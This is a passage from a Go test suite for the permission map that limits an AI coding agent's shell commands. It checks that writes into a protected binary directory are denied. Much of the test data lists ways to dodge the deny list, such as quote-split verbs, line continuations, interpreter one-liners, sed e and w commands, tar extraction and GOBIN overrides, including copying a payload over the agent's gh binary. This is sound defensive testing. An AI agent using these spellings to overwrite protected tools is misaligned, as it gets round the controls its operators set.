	for _, d := range []string{realBin, realWorktree} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	binDir = filepath.Join(t.TempDir(), "bin-link")
	worktree = filepath.Join(t.TempDir(), "worktree-link")
	if err := os.Symlink(realBin, binDir); err != nil {
		t.Skipf("cannot create a symlink here: %v", err)
	}
	if err := os.Symlink(realWorktree, worktree); err != nil {
		t.Fatal(err)
	}
	return binDir, worktree
}

// TestOpenCodeConfigFitsEnvLimit asserts the whole worst-case config fits
// the variable that carries it: spawning OpenCode failed with E2BIG once the
// bin-dir denies outgrew it (#3627, #3638).
func TestOpenCodeConfigFitsEnvLimit(t *testing.T) {
	binDir, worktree := openCodeWorstCaseDirs(t)
	in, err := OpenCodeConfigInputFor(lmStudioSettings(), RunOptions{
		Stage:        "feature-dev",
		Model:        "lmstudio/qwen/qwen3.8-27b",
		MaxTurns:     40,
		AllowedTools: []string{"Bash", "Read", "Edit", "Write", "Glob", "Grep", "Task"},
		WorktreeDir:  worktree,
	}, goldenRunRoot, envLookup(nil))
	if err != nil {
		t.Fatal(err)
	}
	in.Repository = goldenRepository(t)
	in.BinDir = binDir
	cfg, err := BuildOpenCodeConfig(in)
	if err != nil {
		t.Fatal(err)
	}
	for _, p := range openCodeShellBinDirDenyPatterns(binDir, worktree) {
		enc, err := json.Marshal(p)
		if err != nil {
			t.Fatal(err)
		}
		if !strings.Contains(cfg.Content, string(enc)) {
			t.Fatalf("the config does not carry bin-dir deny %s", enc)
		}
	}
	if openCodeConfigContentBudget >= openCodeConfigEnvLimit {
		t.Fatalf("budget %d is not below the limit %d", openCodeConfigContentBudget, openCodeConfigEnvLimit)
	}
	n := openCodeConfigEnvSize(cfg.Content)
	if err := checkOpenCodeConfigContentSize(cfg.Content); err != nil {
		t.Errorf("worst-case config refused: %v", err)
	}
	t.Logf("OPENCODE_CONFIG_CONTENT is %d bytes, budget %d, limit %d", n, openCodeConfigContentBudget, openCodeConfigEnvLimit)
	if headroom := openCodeConfigContentBudget - n; headroom < openCodeConfigHeadroom {
		t.Errorf("worst-case config leaves %d bytes below the budget, want >= %d: the next guard addition would refuse a run",
			headroom, openCodeConfigHeadroom)
	}
}

// TestOpenCodeConfigFitsEnvLimitUnderVerbLedComponent: a bin dir below a
// component that starts with a write verb (a home such as /home/rmiller) keeps
// that component in its trimmed forms, so the config is larger than the
// worst case above; it still fits the budget (#4163).
func TestOpenCodeConfigFitsEnvLimitUnderVerbLedComponent(t *testing.T) {
	binDir, worktree := openCodeWorstCaseDirsUnder(t, "rm"+strings.Repeat("x", 38))
	in, err := OpenCodeConfigInputFor(lmStudioSettings(), RunOptions{
		Stage:        "feature-dev",
		Model:        "lmstudio/qwen/qwen3.8-27b",
		MaxTurns:     40,
		AllowedTools: []string{"Bash", "Read", "Edit", "Write", "Glob", "Grep", "Task"},
		WorktreeDir:  worktree,
	}, goldenRunRoot, envLookup(nil))
	if err != nil {
		t.Fatal(err)
	}
	in.Repository = goldenRepository(t)
	in.BinDir = binDir
	cfg, err := BuildOpenCodeConfig(in)
	if err != nil {
		t.Fatalf("config under a verb-led component refused: %v", err)
	}
	n := openCodeConfigEnvSize(cfg.Content)
	t.Logf("OPENCODE_CONFIG_CONTENT is %d bytes, %d below the budget %d", n, openCodeConfigContentBudget-n, openCodeConfigContentBudget)
}

// openCodeConfigHeadroom is the room OPENCODE_CONFIG_CONTENT keeps below
// openCodeConfigContentBudget, so a guard addition that eats it fails a test
// with a measured number before it refuses a run (#4163).
const openCodeConfigHeadroom = 8 << 10

// TestOpenCodeConfigBinDirHeadroom: the TestOpenCodeConfigGolden inputs with a
// 100-byte bin dir stay at least openCodeConfigHeadroom below the budget
// (#4163). The bin dir has three components, so trimming does not shorten it.
func TestOpenCodeConfigBinDirHeadroom(t *testing.T) {
	in, err := OpenCodeConfigInputFor(lmStudioSettings(), RunOptions{
		Stage:       "feature-dev",
		Model:       "lmstudio/qwen/qwen3.8-27b",
		MaxTurns:    40,
		WorktreeDir: goldenWorktree,
	}, goldenRunRoot, envLookup(nil))
	if err != nil {
		t.Fatal(err)
	}
	in.Repository = goldenRepository(t)
	in.BinDir = "/" + strings.Repeat("a", 40) + "/" + strings.Repeat("b", 40) + "/" + strings.Repeat("c", 17)
	if len(in.BinDir) != 100 {
		t.Fatalf("bin dir is %d bytes, want 100", len(in.BinDir))
	}
	if forms := openCodeShellBinDirForms(in.BinDir, goldenWorktree); !slices.Equal(forms, []string{in.BinDir}) {
		t.Fatalf("forms = %q, want the whole 100-byte bin dir", forms)
	}
	cfg, err := BuildOpenCodeConfig(in)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(cfg.Content, in.BinDir) {
		t.Fatal("the config carries no bin-dir deny")
	}
	n := openCodeConfigEnvSize(cfg.Content)
	headroom := openCodeConfigContentBudget - n
	t.Logf("OPENCODE_CONFIG_CONTENT is %d bytes, %d below the budget %d", n, headroom, openCodeConfigContentBudget)
	if headroom < openCodeConfigHeadroom {
		t.Errorf("config with a 100-byte bin dir leaves %d bytes below the budget, want >= %d", headroom, openCodeConfigHeadroom)
	}
}

// TestOpenCodeShellBinDirFormsTrimmed: each bin-dir form is cut to its last
// three components, lengthened while a dropped component would let a pattern
// deny running the binary (#4163).
func TestOpenCodeShellBinDirFormsTrimmed(t *testing.T) {
	for _, c := range []struct{ form, want string }{
		{"/a/b/c/d/e/f", "/d/e/f"},
		{"../../x/y/z/w", "/y/z/w"},
		{"/a/b/c", "/a/b/c"},
		{"/a/b", "/a/b"},
		{"../x/y", "../x/y"},
		// A dropped `/rmiller` would put `/rm` before the suffix.
		{"/home/rmiller/.vscode/ext/dist/bin", "/rmiller/.vscode/ext/dist/bin"},
		{"/home/rmiller/ext/dist/bin", "/rmiller/ext/dist/bin"},
		{"/a/cpx/b/c/d", "/cpx/b/c/d"},
		// No suffix escapes a verb-led first component: the form stays whole.
		{"/cpx/b/c/d", "/cpx/b/c/d"},
	} {
		if got := openCodeTrimBinDirForm(c.form); got != c.want {
			t.Errorf("openCodeTrimBinDirForm(%q) = %q, want %q", c.form, got, c.want)
		}
	}
	if got := openCodeShellBinDirForms("/p/q/r/s/t", ""); !slices.Equal(got, []string{"/r/s/t"}) {
		t.Errorf("forms of /p/q/r/s/t = %q, want [/r/s/t]", got)
	}
}

// TestOpenCodeGlobMatchAgreesWithWildcardMatch: the uncached matcher the trim
// probe uses decides every per-form pattern the way OpenCode's does (#4163).
func TestOpenCodeGlobMatchAgreesWithWildcardMatch(t *testing.T) {
	targets := []string{
		"/home/rmiller/ext/dist/bin/gh", "cp x /a/ext/dist/bin/gh", "echo x > /ext/dist/bin/gh",
		"python3 -c 'x' /ext/dist/bin/gh", "GOBIN=/ext/dist/bin go install", "", "/ext/dist/bin",
		"sed -i s/a/b/ /ext/dist/bin/gh", "é/ext/dist/bin/ü",
	}
	patterns := append(openCodeShellBinDirFormPatterns("/ext/dist/bin"), "", "*", "?", "??*", "é*ü", "a*b*c")
	for _, target := range targets {
		for _, p := range patterns {
			if got, want := openCodeGlobMatch(target, p), openCodeWildcardMatch(target, p); got != want {
				t.Errorf("openCodeGlobMatch(%q, %q) = %v, openCodeWildcardMatch says %v", target, p, got, want)
			}
		}
	}
}

// TestOpenCodeShellBinDirLongBinDirVerdicts: with a bin dir of many
// components, writes through its full path stay denied and running its
// binary stays allowed, also when a dropped component starts with a write
// verb (#4163).
func TestOpenCodeShellBinDirLongBinDirVerdicts(t *testing.T) {
	for _, binDir := range []string{
		"/home/ubuntu/.vscode-server/extensions/nightgauge.nightgauge-0.8.13-rc.22/dist/bin",
		"/home/rmiller/.vscode-server/extensions/nightgauge.nightgauge-0.8.13-rc.22/dist/bin",
		"/srv/cpanel/tools/bin",
	} {
		pm := openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}}, binDir, "").Shell
		gh := binDir + "/gh"
		for _, cmd := range []string{"cp x " + gh, "echo x > " + gh, "rm -f " + gh, "python3 -c 'x' " + gh} {
			if got := openCodePatternAction(pm, cmd); got != openCodeDeny {
				t.Errorf("%q resolves to %q, want %q", cmd, got, openCodeDeny)
			}
		}
		for _, cmd := range []string{gh + " pr list", gh + " issue view 1 --json title"} {
			if got := openCodePatternAction(pm, cmd); got != openCodeAllow {
				t.Errorf("%q resolves to %q, want %q: running the binary must stay allowed", cmd, got, openCodeAllow)
			}
		}
	}
}

// TestOpenCodeShellBinDirTrimmedSymlinkVerdicts: a symlinked bin dir below a
// verb-led component, with a worktree outside it, keeps every spelling (link,
// resolved, worktree-relative) denied for writes and allowed for runs (#4163).
func TestOpenCodeShellBinDirTrimmedSymlinkVerdicts(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	realBin := filepath.Join(base, "rmiller", ".vscode", "extensions", "ng-0.8.13", "dist", "bin")
	worktree := filepath.Join(base, "wt", "repo")
	for _, d := range []string{realBin, worktree} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	link := filepath.Join(t.TempDir(), "bin-link")
	if err := os.Symlink(realBin, link); err != nil {
		t.Skipf("cannot create a symlink here: %v", err)
	}
	spellings := []string{link, realBin}
	for _, abs := range []string{link, realBin} {
		if rel, err := filepath.Rel(worktree, abs); err == nil {
			spellings = append(spellings, rel)
		}
	}
	pm := openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}, WorktreeDir: worktree}, link, "").Shell
	for _, dir := range spellings {
		gh := dir + "/gh"
		for _, cmd := range []string{"cp x " + gh, "echo x > " + gh, "node -e 'x' " + gh} {
			if got := openCodePatternAction(pm, cmd); got != openCodeDeny {
				t.Errorf("%q resolves to %q, want %q", cmd, got, openCodeDeny)
			}
		}
		if cmd := gh + " pr list"; openCodePatternAction(pm, cmd) != openCodeAllow {
			t.Errorf("%q is not allowed: running the binary must stay allowed", cmd)
		}
	}
}

// openCodeShellBinDirDenyListBudget caps the bin-dir shell deny entries. The
// rest of the worst-case config is about 58 KiB, so 72 KiB of denies keeps
// the whole config near the 120 KiB budget and flags deny-list growth in a
// test before the runtime check refuses a real run (#3628).
const openCodeShellBinDirDenyListBudget = 72 << 10

// TestBuildOpenCodeConfigRefusesOverBudget: a bin dir long enough to push
// the deny list past the budget fails the build with the named error (#3628).
func TestBuildOpenCodeConfigRefusesOverBudget(t *testing.T) {
	_, worktree := openCodeWorstCaseDirs(t)
	longBin := filepath.Join(t.TempDir(), strings.Repeat("b", 200), strings.Repeat("c", 200))
	if err := os.MkdirAll(longBin, 0o755); err != nil {
		t.Fatal(err)
	}
	in, err := OpenCodeConfigInputFor(lmStudioSettings(), RunOptions{
		Stage:        "feature-dev",
		Model:        "lmstudio/qwen/qwen3.8-27b",
		MaxTurns:     40,
		AllowedTools: []string{"Bash", "Read", "Edit", "Write", "Glob", "Grep", "Task"},
		WorktreeDir:  worktree,
	}, goldenRunRoot, envLookup(nil))
	if err != nil {
		t.Fatal(err)
	}
	in.Repository = goldenRepository(t)
	in.BinDir = longBin
	cfg, err := BuildOpenCodeConfig(in)
	if !errors.Is(err, ErrOpenCodeConfigTooLarge) {
		t.Fatalf("err = %v, want ErrOpenCodeConfigTooLarge", err)
	}
	if cfg.Content != "" {
		t.Error("a refused build returned content")
	}
}

// TestOpenCodeShellBinDirDenyListSize holds the bin-dir shell deny entries
// for the worst-case dirs within openCodeShellBinDirDenyListBudget (#3628).
func TestOpenCodeShellBinDirDenyListSize(t *testing.T) {
	binDir, worktree := openCodeWorstCaseDirs(t)
	patterns := openCodeShellBinDirDenyPatterns(binDir, worktree)
	total := 0
	for _, p := range patterns {
		enc, err := json.Marshal(p)
		if err != nil {
			t.Fatal(err)
		}
		total += len(enc) + len(`:"deny",`)
	}
	t.Logf("bin-dir deny list: %d patterns, %d bytes", len(patterns), total)
	if total > openCodeShellBinDirDenyListBudget {
		t.Errorf("bin-dir deny list is %d bytes, want <= %d", total, openCodeShellBinDirDenyListBudget)
	}
}

// TestOpenCodeShellBinDirDenyInterpreters: every interpreter family the
// careful gate fails closed on, versioned names included, is denied when its
// command names binDir, through the link and the resolved form (#3890). The
// same interpreter writing elsewhere stays allowed.
func TestOpenCodeShellBinDirDenyInterpreters(t *testing.T) {
	binDir, worktree := openCodeWorstCaseDirs(t)
	pm := openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}, WorktreeDir: worktree}, binDir, "").Shell
	resolvedBin, err := filepath.EvalSymlinks(binDir)
	if err != nil {
		t.Fatal(err)
	}
	interpreters := []string{"python", "python3.12", "ruby", "ruby3.3", "node", "node22", "nodejs",
		"nodejs20", "php", "php8.2", "bun", "deno", "lua", "luajit", "osascript",
		"tclsh", "tclsh8.6", "wish", "wish8.6", "expect",
		"tclkit", "tclkit8.6", "jimsh", "jimsh0.82", "pwsh", "pwsh7", "pwsh-preview"}
	for _, dir := range []string{binDir, resolvedBin} {
		gh := dir + "/gh"
		var cmds []string
		for _, interp := range interpreters {
			cmds = append(cmds, interp+" -e 'x' "+gh)
		}
		// No redirect token: only the awk glob can deny these.
		for _, awk := range []string{"awk", "gawk", "mawk", "nawk"} {
			cmds = append(cmds, awk+" -v f="+gh+` 'BEGIN{print "x" >f}'`)
		}
		// Accepted over-denies: a word holding an interpreter name before binDir.
		cmds = append(cmds, "ls node_modules "+gh, "ls expectations "+gh)
		for _, cmd := range cmds {
			if got := openCodePatternAction(pm, cmd); got != openCodeDeny {
				t.Errorf("%q resolves to %q, want %q", cmd, got, openCodeDeny)
			}
		}
	}
	// Bare verbs plus one character, the space and tab the `?` suffix takes
	// (#3890), for write verbs and flag-gated writers alike.
	var bare []string
	for _, w := range hooks.BinDirFlagWriters {
		bare = append(bare, w.Verb)
	}
	for _, verb := range append(bare, openCodeShellBinDirWriteVerbs...) {
		for _, cmd := range []string{verb + " ", verb + "\t"} {
			if got := openCodePatternAction(pm, cmd); got != openCodeDeny {
				t.Errorf("bare %q resolves to %q, want %q", cmd, got, openCodeDeny)
			}
		}
	}
	for _, cmd := range []string{"node22 -e 'x' /tmp/out", "ruby -e 'x' /tmp/out", "awk '{print}' /tmp/in",
		"tclsh x.tcl /tmp/out", "wish x.tcl /tmp/out",
		"expect x.exp /tmp/out", "pwsh x.ps1 /tmp/out", "tclkit x.tcl /tmp/out",
		binDir + "/gh pr view 1", resolvedBin + "/gh pr view 1"} {
		if got := openCodePatternAction(pm, cmd); got == openCodeDeny {
			t.Errorf("%q resolves to %q, want it allowed", cmd, got)
		}
	}
}

// TestOpenCodeShellBinDirInterpreterPathPrefix: a bin dir whose own path
// holds an interpreter name (`/home/ubuntu` holds `bun`, `/home/pythondev`
// holds `python`) still runs and reads through every form, including the
// merged suffix forms whose path prefix precedes them in a command, while an
// interpreter naming it is denied (#3890, #3613).
func TestOpenCodeShellBinDirInterpreterPathPrefix(t *testing.T) {
	cases := []struct {
		home, linkParent string
		denied           func(dir string) []string
	}{
		{"ubuntu", "php-lua", func(dir string) []string {
			return []string{"bun -e 'x' " + dir + "/gh", "gawk -v f=" + dir + "/gh 'BEGIN{}'"}
		}},
		{"pythondev", "python3-tools", func(dir string) []string {
			return []string{"python3 -c 'x' " + dir + "/gh", "python -m mod " + dir + "/gh",
				"python3 -c \"open('" + dir + "/gh','w')\""}
		}},
	}
	for _, tc := range cases {
		t.Run(tc.home, func(t *testing.T) {
			home := filepath.Join(t.TempDir(), "home", tc.home)
			realBin := filepath.Join(home, ".vscode", "extensions", "nightgauge.nightgauge-0.8.9", "dist", "bin")
			realWorktree := filepath.Join(home, ".nightgauge", "state", "worktrees", "deno-node", "issue-1")
			for _, d := range []string{realBin, realWorktree} {
				if err := os.MkdirAll(d, 0o755); err != nil {
					t.Fatal(err)
				}
			}
			binDir := filepath.Join(t.TempDir(), tc.linkParent, "bin-link")
			if err := os.MkdirAll(filepath.Dir(binDir), 0o755); err != nil {
				t.Fatal(err)
			}
			if err := os.Symlink(realBin, binDir); err != nil {
				t.Skipf("cannot create a symlink here: %v", err)
			}
			resolvedBin, err := filepath.EvalSymlinks(binDir)
			if err != nil {
				t.Fatal(err)
			}
			pm := openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}, WorktreeDir: realWorktree}, binDir, "").Shell
			for _, dir := range []string{binDir, resolvedBin, realBin} {
				for _, cmd := range []string{dir + "/gh pr view 1", "cat " + dir + "/README", "ls " + dir} {
					if got := openCodePatternAction(pm, cmd); got == openCodeDeny {
						t.Errorf("%q resolves to %q, want it allowed", cmd, got)
					}
				}
				for _, cmd := range tc.denied(dir) {
					if got := openCodePatternAction(pm, cmd); got != openCodeDeny {
						t.Errorf("%q resolves to %q, want %q", cmd, got, openCodeDeny)
					}
				}
			}
		})
	}
}

// TestOpenCodeShellBinDirDenyWorstCaseBypasses pins every spelling #3638
// lists against the worst-case bin dir, for every form of it: each is denied
// as whole text (OpenCode 2.4.2) and on at least one line (older OpenCode).
func TestOpenCodeShellBinDirDenyWorstCaseBypasses(t *testing.T) {
	binDir, worktree := openCodeWorstCaseDirs(t)
	pm := openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}, WorktreeDir: worktree}, binDir, "").Shell
	resolvedBin, err := filepath.EvalSymlinks(binDir)
	if err != nil {
		t.Fatal(err)
	}
	resolvedWorktree, err := filepath.EvalSymlinks(worktree)
	if err != nil {
		t.Fatal(err)
	}
	type form struct{ label, dir string }
	forms := []form{{"link", binDir}, {"resolved", resolvedBin}}
	for _, w := range []struct{ label, dir string }{{"link", worktree}, {"resolved", resolvedWorktree}} {
		for _, b := range forms[:2] {
			if rel, err := filepath.Rel(w.dir, b.dir); err == nil {
				forms = append(forms, form{"rel-" + b.label + "-from-" + w.label, rel})
			}
		}
	}
	seen := map[string]bool{}
	for _, f := range forms {
		if seen[f.dir] {
			continue
		}
		seen[f.dir] = true
		// Each distinct form runs in parallel: under -race the matching is
		// CPU-bound and the forms share no state but pm, which is read-only.
		t.Run(f.label, func(t *testing.T) {
			t.Parallel()
			// Lines repeat across cases, and pm never changes, so each distinct
			// request is resolved once (#3929).
			memo := map[string]string{}
			action := func(request string) string {
				got, ok := memo[request]
				if !ok {
					got = openCodePatternAction(pm, request)
					memo[request] = got
				}
				return got
			}
			// A plain loop instead of one subtest per case: ~2,000 subtests spent a
			// third of the run on goroutine handoff (#3929). label names the case.
			denied := func(label, cmd string) {
				t.Helper()
				if got := action(cmd); got != openCodeDeny {
					t.Errorf("%s: whole text %q resolves to %q, want %q", label, cmd, got, openCodeDeny)
				}
				for _, line := range strings.Split(cmd, "\n") {
					if action(line) == openCodeDeny {
						return
					}
				}
				t.Errorf("%s: no line of %q resolves to %q", label, cmd, openCodeDeny)
			}
			gh := f.dir + "/gh"
			// The continuation lands inside the bin dir, before "bin/gh", so no
			// line names a whole bin-dir form.
			splitAt := len(gh) - len("bin/gh") - 1
			cases := []struct{ name, cmd string }{
				{"braced", "{cp,src," + gh + "}"},
				{"split backslash", "c\\p src " + gh},
				{"split double quotes", `c""p src ` + gh},
				{"split single quote", "'c'p src " + gh},
				{"joined", "cp \\\nsrc " + gh},
			}
			for _, verb := range openCodeShellBinDirWriteVerbs {
				cases = append(cases,
					struct{ name, cmd string }{verb + " escaped", "\\" + verb + " src " + gh},
					struct{ name, cmd string }{verb + " double-quoted", `"` + verb + `" src ` + gh},
					struct{ name, cmd string }{verb + " single-quoted", "'" + verb + "' src " + gh},
				)
				for _, spelling := range []string{verb, "/bin/" + verb, "x=1 /bin/" + verb, "\t" + verb,
					"`" + verb, "\\" + verb, `"` + verb + `"`, "'" + verb + "'"} {
					cases = append(cases,
						struct{ name, cmd string }{
							fmt.Sprintf("%q continued", spelling), spelling + " src \\\n" + gh,
						},
						struct{ name, cmd string }{
							fmt.Sprintf("%q path split across continuation", spelling),
							spelling + " src " + gh[:splitAt] + "\\\n" + gh[splitAt:],
						},
					)
				}
			}
			for _, c := range cases {
				denied(f.label+"/"+c.name, c.cmd)
			}
			for _, cmd := range []string{gh + " pr view", "which cp", "ls /bin/cp", "go test ./... \\",
				gh + " pr create --title x \\"} {
				if got := action(cmd); got != openCodeAllow {
					t.Errorf("%s: %q resolves to %q, want %q", f.label, cmd, got, openCodeAllow)
				}
			}
		})
	}
	// Accepted fail-safe (#3638): a continued line naming a verb after `/`.
	if got := openCodePatternAction(pm, "ls /usr/bin/install \\"); got != openCodeDeny {
		t.Errorf("continued ls /usr/bin/install resolves to %q, want the accepted fail-safe %q", got, openCodeDeny)
	}
}

// TestOpenCodeCommonPathSuffix pins the shared suffix the bin-dir forms
// collapse to (#3627).
func TestOpenCodeCommonPathSuffix(t *testing.T) {
	for _, c := range []struct {
		forms []string
		want  string
	}{
		{[]string{"/a/b/c"}, "/a/b/c"},
		{[]string{"/var/x/bin", "/private/var/x/bin", "../../x/bin"}, "/x/bin"},
		{[]string{"/a/bin", "../bin"}, "/bin"},
		{[]string{"/a/b", "/c/d"}, ""},
		{nil, ""},
	} {
		if got := openCodeCommonPathSuffix(c.forms); got != c.want {
			t.Errorf("openCodeCommonPathSuffix(%q) = %q, want %q", c.forms, got, c.want)
		}
	}
	// One component is too broad to stand for the forms: they stay separate.
	if got := openCodeShellBinDirForms("/a/bin", ""); !slices.Equal(got, []string{"/a/bin"}) {
		t.Errorf("forms of /a/bin = %q", got)
	}
}

// TestOpenCodeShellPermissionDeniesRelativeBinDirWrites: a bin dir outside the
// worktree is denied by its worktree-relative `../` path too (#3615), and a bin
// dir inside the worktree emits no bare relative pattern.
func TestOpenCodeShellPermissionDeniesRelativeBinDirWrites(t *testing.T) {
	parent := t.TempDir()
	wt := filepath.Join(parent, "wt", "repo")
	bin := filepath.Join(parent, "tools", "bin")
	for _, d := range []string{wt, bin} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(wt, ".git"), []byte("gitdir: x\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	pm := openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}, WorktreeDir: wt}, bin, "").Shell
	for _, cmd := range []string{
		"cp /tmp/payload.sh ../../tools/bin/gh",
		"cp /tmp/payload.sh ./../../tools/bin/gh",
		"echo x > ../../tools/bin/gh",
	} {
		if got := openCodePatternAction(pm, cmd); got != openCodeDeny {
			t.Errorf("shell %q resolves to %q, want %q", cmd, got, openCodeDeny)
		}
	}
	if got := openCodePatternAction(pm, "cp a ../other/gh"); got == openCodeDeny {
		t.Errorf("unrelated relative write resolves to deny")
	}

	inside := filepath.Join(wt, "bin")
	for _, p := range openCodeShellBinDirDenyPatterns(inside, wt) {
		if strings.Contains(p, " *bin*") || p == "*>*bin*" {
			t.Errorf("inside-worktree bin dir emitted bare relative pattern %q", p)
		}
	}
	pm = openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}, WorktreeDir: wt}, inside, "").Shell
	if got := openCodePatternAction(pm, "cp a build/bin-out"); got == openCodeDeny {
		t.Errorf("inside-worktree bin dir denies unrelated write")
	}
}

// The stage's binary copy directory (#3688) is denied to edit and write, is
// not on the external_directory allow-list, and is not named by the shell
// deny-list, which keeps the operator's binDir alone.
func TestOpenCodePermissionMapDeniesTheStageBinDirToEditAndWrite(t *testing.T) {
	wt := t.TempDir()
	root := filepath.Join(t.TempDir(), "runs", "r")
	stageBinDir := OpenCodeStageBinDir(root)
	opts := RunOptions{AllowedTools: []string{"Read", "Edit", "Write", "Bash"}, WorktreeDir: wt}
	with, err := json.Marshal(openCodePermissionMap(opts, "", stageBinDir))
	if err != nil {
		t.Fatal(err)
	}
	without, err := json.Marshal(openCodePermissionMap(opts, "", ""))
	if err != nil {
		t.Fatal(err)
	}
	var withMap, withoutMap map[string]json.RawMessage
	_ = json.Unmarshal(with, &withMap)
	_ = json.Unmarshal(without, &withoutMap)
	tail := filepath.ToSlash(filepath.Join("runs", "r", "bin")) + "/**"
	for key, raw := range withMap {
		names := strings.Contains(string(raw), tail)
		switch key {
		case "edit", "write":
			if !names || !strings.Contains(string(raw), "deny") {
				t.Errorf("%s does not deny %s: %s", key, tail, raw)
			}
		default:
			if names {
				t.Errorf("%s names the stage bin dir; only edit and write may: %s", key, raw)
			}
			if string(raw) != string(withoutMap[key]) {
				t.Errorf("%s changed with a stage bin dir:\nwith    %s\nwithout %s", key, raw, withoutMap[key])
			}
		}
	}
	if strings.HasPrefix(stageBinDir, wt) {
		t.Errorf("the stage bin dir %s is under the worktree %s", stageBinDir, wt)
	}
	if OpenCodeStageBinDir("") != "" {
		t.Error("a dispatch with no run root got a stage bin dir")
	}
}

// TestOpenCodeShellPermissionDeniesBinDirFlagWriters: the flag-gated writers
// shared with the runtime resolver (hooks.BinDirFlagWriters) are denied into
// binDir, absolute and `../`-relative, while their read-only uses on binDir
// and their writes elsewhere stay allowed (#3613).
func TestOpenCodeShellPermissionDeniesBinDirFlagWriters(t *testing.T) {
	parent := t.TempDir()
	wt := filepath.Join(parent, "wt", "repo")
	bin := filepath.Join(parent, "tools", "bin")
	for _, d := range []string{wt, bin} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(wt, ".git"), []byte("gitdir: x\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	pm := openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}, WorktreeDir: wt}, bin, "").Shell
	for _, dir := range []string{bin, "../../tools/bin"} {
		for _, cmd := range []string{
			"sed -i s/a/b/ " + dir + "/gh",
			"sed -i.bak s/a/b/ " + dir + "/gh",
			"sed -Ei s/a/b/ " + dir + "/gh",
			"sed --in-place s/a/b/ " + dir + "/gh",
			"perl -pi -e s/a/b/ " + dir + "/gh",
			"perl -lpi -e s/a/b/ " + dir + "/gh",
			"perl -0pi -e s/a/b/ " + dir + "/gh",
			"sed -nEi s/a/b/ " + dir + "/gh",
			"perl -i -pe s/a/b/ " + dir + "/gh",
			"tar -xf /tmp/a.tar -C " + dir,
			"tar -xf /tmp/a.tar --directory=" + dir,
			"tar -xC " + dir + " -f /tmp/a.tar",
			"tar xC " + dir + " -f /tmp/a.tar",
			"tar -xvzC " + dir + " -f /tmp/a.tgz",
			"tar xvzC " + dir + " -f /tmp/a.tgz",
			"tar -xf /tmp/a.tar --direc=" + dir,
			"unzip -od " + dir + " /tmp/a.zip",
			"unzip -o /tmp/a.zip -d " + dir,
			"go build -o " + dir + "/gh .",
			"python3 -c \"open('" + dir + "/gh','w').write('x')\"",
			"sed\n-i s/a/b/ " + dir + "/gh",
			// #3877: sed w, perl -e open, tar -P, unzip -:.
			"sed -n 'w " + dir + "/gh'",
			"sed 's/a/b/w " + dir + "/gh' /tmp/x",
			"sed -n 'w" + dir + "/gh'",
			"perl -e 'open(F,\">\",\"" + dir + "/gh\")'",
			"tar -xPf /tmp/a.tar " + dir + "/gh",
			"tar --absolute-names -xf /tmp/a.tar " + dir + "/gh",
			"tar xPf /tmp/a.tar " + dir + "/gh",
			"unzip -: " + dir + "/a.zip",
			"unzip -o: /tmp/a.zip -d " + dir,
			// #3878/#3879: long clusters, abbreviations, go -C and GOBIN.
			"perl -0777pi -e s/a/b/ " + dir + "/gh",
			"sed -nrsuEi s/a/b/ " + dir + "/gh",
			"sed --in s/a/b/ " + dir + "/gh",
			"tar --ab --ext -f /tmp/a.tar " + dir + "/gh",
			"GOBIN=" + dir + " go install ./cmd/x",
			"export GOBIN=" + dir,
			"go env -w GOBIN=" + dir,
			// #3887: persisted go env.
			"go env -w GOENV=" + dir + "/env",
			"GOENV=" + dir + "/env go env -w X=y",
			"go env -w GOFLAGS=-o=" + dir + "/gh",
			"go -C " + dir + " build",
			// #4164: sed e command and s///e flag run a command.
			"sed 's/a/b/e' " + dir + "/x",
			"sed \"s/a/b/ge\" " + dir + "/x",
			"sed 'e touch " + dir + "/gh'",
			"sed '1e cmd' " + dir + "/x",
			"sed 's/a/b/e;p' " + dir + "/x",
			"sed s/a/b/e " + dir + "/x",
			"sed 'ecat' " + dir + "/x",
			"sed \"ecat\" " + dir + "/x",
		} {
			if got := openCodePatternAction(pm, cmd); got != openCodeDeny {
				t.Errorf("shell %q resolves to %q, want %q", cmd, got, openCodeDeny)
			}
		}
	}
	for _, cmd := range []string{
		"sed -n p " + bin + "/x",
		"sed -n 's/a/b/p' " + bin + "/x",
		"sed 's/a/b/e' /tmp/x",
		"tar -tf " + bin + "/a.tar",
		"unzip -l " + bin + "/a.zip",
		"go version " + bin + "/nightgauge",
		bin + "/nightgauge doctor",
		"sed -i s/a/b/ /tmp/gh",
		"perl -pi -e s/a/b/ /tmp/gh",
		"tar -xf /tmp/a.tar -C /tmp/out",
		"unzip -o /tmp/a.zip -d /tmp/out",
		"go build -o /tmp/gh .",
		"python3 -c \"open('/tmp/gh','w')\"",
		"grep -i x " + bin + "/f",
		"unzip -: /tmp/a.zip -d /tmp/out",
		"tar -xPf /tmp/a.tar",
		"sed -n 'w /tmp/o' /tmp/i",
		"perl -ne 'print' " + bin + "/gh",
		"perl -e 'print 1' " + bin + "/gh",
		"perl -lne 'print if /x/' " + bin + "/gh",
		"GOBIN=/tmp/b go install ./x",
		"GOFLAGS=-o=/tmp/gh go build .",
		"GOENV=/tmp/env go env -w X=y",
		"go -C /tmp build",
	} {
		if got := openCodePatternAction(pm, cmd); got == openCodeDeny {
			t.Errorf("shell %q resolves to deny, want allowed", cmd)
		}
	}
	// The globs are unanchored, so a writer verb as a substring before its
	// flag and binDir is denied too, accepted as fail-safe (ADR-002 of #3615).
	for _, cmd := range []string{
		"cargo -o " + bin + "/x",
		"echo used -i " + bin + "/x",
		// #4164: ?*e * also takes a read-only sed -e before binDir.
		"sed -e 's/a/b/' " + bin + "/x",
	} {
